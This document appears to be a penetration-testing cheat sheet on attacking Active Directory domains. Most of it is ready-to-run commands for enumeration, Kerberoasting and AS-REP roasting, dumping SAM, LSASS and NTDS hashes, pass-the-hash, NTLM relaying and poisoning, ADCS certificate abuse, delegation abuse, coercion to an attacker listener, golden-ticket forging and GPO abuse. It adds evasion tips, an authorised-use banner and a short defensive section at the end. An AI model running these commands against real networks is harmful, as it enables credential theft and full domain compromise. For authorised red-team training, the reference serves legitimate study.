# Active Directory Attacks

The AD attack chain — enumeration, credential access, lateral movement and
domain privilege escalation. `DC` = domain controller IP, `example.local` = domain.

**Authorised engagements only.** AD attacks are noisy and disruptive; stay in scope.

---

## Enumeration (unauthenticated / low-priv)

```bash
# find the domain controller
nmap -p88,389,445,636 192.168.1.0/24
nxc smb 192.168.1.0/24                                   # names, OS, signing, domain

# null / guest
enum4linux-ng -A DC
nxc smb DC -u '' -p '' --shares
rpcclient -U "" -N DC                                     # enumdomusers, querydominfo

# user enumeration via Kerberos (no creds)
kerbrute userenum -d example.local --dc DC users.txt
nxc smb DC -u users.txt -p '' --continue-on-success       # check valid users

# RID cycling
impacket-lookupsid guest@DC
```

## Authenticated enumeration

```bash
nxc smb DC -u user -p pass --users --groups --pass-pol --shares
nxc ldap DC -u user -p pass --users
ldapdomaindump ldap://DC -u 'example.local\user' -p pass -o loot/
windapsearch -d example.local -u user -p pass --da --computers
```

## BloodHound (map attack paths)

```bash
# collect from Linux
bloodhound-python -c All -d example.local -u user -p pass -ns DC --zip
# or run SharpHound.exe / Invoke-BloodHound on a Windows host
# then import the .zip into the BloodHound GUI and run queries:
#   "Shortest paths to Domain Admins", "Kerberoastable users", etc.
nxc ldap DC -u user -p pass --bloodhound --collection All   # nxc can collect too
```

## Kerberos attacks

```bash
# AS-REP roasting (users with "do not require preauth")
impacket-GetNPUsers example.local/ -usersfile users.txt -no-pass -dc-ip DC
# -> crack with hashcat -m 18200

# Kerberoasting (service accounts with SPNs)
impacket-GetUserSPNs example.local/user:pass -dc-ip DC -request
# -> crack with hashcat -m 13100

# Pass-the-ticket / overpass-the-hash with tickets (.ccache)
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass example.local/user@target
```

## Credential dumping

```bash
# local SAM / LSA
nxc smb target -u admin -p pass --sam --lsa
impacket-secretsdump admin:pass@target

# domain hashes from the DC (DCSync — needs replication rights)
impacket-secretsdump example.local/user:pass@DC
nxc smb DC -u user -p pass --ntds                          # dump NTDS.dit

# LSASS memory (on a Windows host)
#   mimikatz: sekurlsa::logonpasswords
#   lsassy / nanodump / procdump + pypykatz offline
pypykatz lsa minidump lsass.dmp
```

## Lateral movement / exec

```bash
impacket-psexec example.local/admin:pass@target            # SYSTEM shell (noisy)
impacket-wmiexec example.local/admin:pass@target           # quieter, WMI
impacket-smbexec example.local/admin:pass@target
evil-winrm -i target -u admin -p pass                       # if WinRM (5985)
nxc smb target -u admin -p pass -x "whoami"                 # run a command
nxc winrm target -u admin -H <nthash>                       # pass-the-hash over WinRM
```

## Pass-the-hash / overpass-the-hash

```bash
nxc smb target -u admin -H aad3b4...:nthash                 # authenticate with the NT hash
impacket-psexec -hashes :NTHASH example.local/admin@target
evil-winrm -i target -u admin -H NTHASH
```

## NTLM relaying & poisoning (lab networks)

```bash
# capture NetNTLM hashes via LLMNR/NBT-NS/mDNS poisoning
sudo responder -I eth0 -wd                                  # -> crack with hashcat -m 5600
# relay instead of crack (requires SMB signing disabled on targets)
impacket-ntlmrelayx -tf targets.txt -smb2support
# IPv6 DNS takeover -> relay to LDAP (very effective in default AD)
mitm6 -d example.local        # + ntlmrelayx -6 -t ldaps://DC --delegate-access
```

## ADCS (certificate services) — Certipy

```bash
certipy find -u user@example.local -p pass -dc-ip DC -vulnerable   # find ESC1-ESC8
certipy req -u user@example.local -p pass -ca CA-NAME -template VulnTemplate -upn administrator@example.local
certipy auth -pfx administrator.pfx -dc-ip DC               # -> TGT / NT hash
```

## Persistence / domain dominance (reference)

```text
Golden Ticket   - forge a TGT with the krbtgt hash (mimikatz / impacket-ticketer)
Silver Ticket   - forge a service ticket with a service account hash
DCSync          - pull any user's hash with replication rights (secretsdump)
Skeleton Key / DSRM / AdminSDHolder - classic persistence techniques
```

---

# Advanced

## Delegation abuse

```bash
# Unconstrained delegation: compromise such a host, coerce a DC to auth to it,
#   capture its TGT from memory -> DCSync. (Rubeus monitor / mimikatz on the host.)
# Constrained delegation (S4U): if you control an account with msDS-AllowedToDelegateTo
impacket-getST -spn cifs/target.example.local -impersonate administrator example.local/svc:pass
# Resource-Based Constrained Delegation (RBCD): if you can write msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-from FAKE$ -delegate-to TARGET$ -action write example.local/user:pass
impacket-getST -spn cifs/target -impersonate administrator -dc-ip DC example.local/FAKE$:pass
```

## Shadow Credentials (ADCS / msDS-KeyCredentialLink)

```bash
certipy shadow auto -u user@example.local -p pass -account victim -dc-ip DC
# or pywhisker to add a key credential, then PKINIT -> TGT/NT hash
```

## Coercion → relay chains

```bash
# force a target (often a DC) to authenticate to you, then relay that auth
impacket-ntlmrelayx -t ldaps://DC --delegate-access -smb2support      # relay to LDAP -> RBCD
impacket-ntlmrelayx -t http://CA/certsrv/certfnsh.asp --adcs --template DomainController  # relay to ADCS (ESC8)
# coercion triggers (run against the victim to make it auth to the relay):
coercer coerce -u user -p pass -d example.local -t DC -l ATTACKER
#   PetitPotam (MS-EFSR), PrinterBug (MS-RPRN), DFSCoerce (MS-DFSNM), ShadowCoerce
```

## Ticket forging (post-compromise persistence)

```text
Golden   krbtgt hash -> forge any TGT (full domain, until krbtgt is rotated twice)
Silver   service account hash -> forge a service ticket for that one service
Diamond  modify a real TGT (blends with legit tickets better than golden)
Sapphire request a real TGT via S4U then swap PAC -> stealthier than golden
```
```bash
impacket-ticketer -nthash <krbtgt> -domain-sid S-1-5-21-... -domain example.local administrator
export KRB5CCNAME=administrator.ccache ; impacket-psexec -k -no-pass example.local/administrator@DC
```

## LAPS, gMSA, GPO

```bash
nxc ldap DC -u user -p pass -M laps                 # read LAPS local-admin passwords (if allowed)
gMSADumper.py -u user -p pass -d example.local       # read gMSA managed passwords
# GPO abuse: if you can edit a GPO, push a scheduled task / script to its linked OUs
SharpGPOAbuse --AddComputerTask --GPOName "Default" --Command cmd.exe ...
pyGPOAbuse "example.local/user:pass" -gpo-id <id> -command "..."
```

## BloodHound at scale (Cypher)

```cypher
// users with a path to Domain Admins
MATCH p=shortestPath((u:User)-[*1..]->(g:Group {name:"DOMAIN ADMINS@EXAMPLE.LOCAL"})) RETURN p
// kerberoastable users that can reach high value
MATCH (u:User {hasspn:true}) RETURN u.name
// computers where owned users are local admin
MATCH (u:User {owned:true})-[:AdminTo]->(c:Computer) RETURN u.name,c.name
```

## OPSEC

- Kerberoast/AS-REP from a low-priv user is quiet; mass LDAP and DCSync are logged (4662/4624/4769).
- Prefer `wmiexec`/`atexec` over `psexec` (psexec drops a service + binary = noisy).
- Rotate between hosts; avoid repeated failed auth (lockouts + alerts). Check `--pass-pol` first.
- Golden tickets with absurd lifetimes stand out — match realistic ticket lifetimes.

## Defending AD (blue team)

- Enable **SMB signing** and **LDAP channel binding/signing** (kills most relaying).
- Disable **LLMNR/NBT-NS/mDNS**; disable **IPv6** if unused (stops mitm6).
- Strong, long service-account passwords (defeats Kerberoasting); use **gMSA**.
- Remove **"do not require preauth"** (stops AS-REP roasting).
- Tier admin accounts; monitor for **DCSync**, ticket anomalies, and ADCS abuse.
- Patch ADCS templates (ESC1–ESC8); restrict enrollment rights.

---

<div align="center">

**Author / Gresa Hisa**

</div>
